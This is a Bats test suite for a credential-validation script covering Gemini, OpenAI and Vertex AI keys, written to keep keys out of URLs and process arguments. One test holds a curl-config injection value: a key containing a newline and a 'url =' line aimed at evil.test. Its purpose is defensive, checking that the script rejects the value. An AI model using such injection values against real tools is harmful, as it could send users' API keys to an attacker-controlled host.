#!/usr/bin/env bats

load test_helper

setup() {
    common_setup
    VALIDATE="$REPO/scripts/checks/validate-env.sh"
}

@test "is valid with no API keys and reports no auth" {
    run bash "$VALIDATE"
    [ "$status" -eq 0 ]
    [ "$(jq -r .valid <<<"$output")" = "true" ]
    [ "$(jq -r .gemini_auth <<<"$output")" = "null" ]
    [ "$(jq -r .openai_auth <<<"$output")" = "false" ]
    [ ! -f "$STUB_LOG_DIR/curl.args" ]
}

@test "accepts well-formed keys without calling the network by default" {
    export GEMINI_API_KEY="AIzaTestKey_123-abc" OPENAI_API_KEY="sk-proj-test_123"
    run bash "$VALIDATE"
    [ "$status" -eq 0 ]
    [ "$(jq -r .gemini_auth <<<"$output")" = "api_key" ]
    [ "$(jq -r .openai_auth <<<"$output")" = "true" ]
    [ ! -f "$STUB_LOG_DIR/curl.args" ]
}

@test "rejects keys with characters that could inject curl config" {
    export GEMINI_API_KEY=$'abc"\nurl = "http://evil.test'
    run bash "$VALIDATE"
    [ "$status" -eq 1 ]
    [ "$(jq -r .valid <<<"$output")" = "false" ]
    [[ "$(jq -r '.errors[0]' <<<"$output")" == *"unexpected characters"* ]]
}

@test "with DEEP_PLAN_TEST_KEYS=1 sends keys in headers, never in the URL or argv" {
    export GEMINI_API_KEY="AIzaSecret123" DEEP_PLAN_TEST_KEYS=1
    respond 200 '{"models": []}'
    run bash "$VALIDATE"
    [ "$status" -eq 0 ]
    grep -q '^header = "x-goog-api-key: AIzaSecret123"$' "$STUB_LOG_DIR/curl.config"
    refute_grep AIzaSecret123 "$STUB_LOG_DIR/curl.args"
    refute_grep AIzaSecret123 "$STUB_LOG_DIR/curl.url"

    unset GEMINI_API_KEY
    export OPENAI_API_KEY="sk-secret456"
    run bash "$VALIDATE"
    [ "$status" -eq 0 ]
    grep -q '^header = "Authorization: Bearer sk-secret456"$' "$STUB_LOG_DIR/curl.config"
    refute_grep sk-secret456 "$STUB_LOG_DIR/curl.args"
}

@test "with DEEP_PLAN_TEST_KEYS=1 reports a rejected key" {
    export OPENAI_API_KEY="sk-bad" DEEP_PLAN_TEST_KEYS=1
    respond 401 '{"error": {"message": "Incorrect API key"}}'
    run bash "$VALIDATE"
    [ "$status" -eq 1 ]
    [[ "$(jq -r '.errors[0]' <<<"$output")" == *"OPENAI_API_KEY was rejected (HTTP 401)"* ]]
    [ "$(jq -r .openai_auth <<<"$output")" = "false" ]
}

@test "detects Vertex AI application default credentials" {
    mkdir -p "$HOME/.config/gcloud"
    echo '{}' >"$HOME/.config/gcloud/application_default_credentials.json"
    run bash "$VALIDATE"
    [ "$(jq -r .gemini_auth <<<"$output")" = "adc_no_config" ]
    [ "$(jq -r '.warnings | length' <<<"$output")" -ge 1 ]

    export GOOGLE_CLOUD_PROJECT=p GOOGLE_CLOUD_LOCATION=us-central1
    run bash "$VALIDATE"
    [ "$(jq -r .gemini_auth <<<"$output")" = "vertex_ai_adc" ]
}
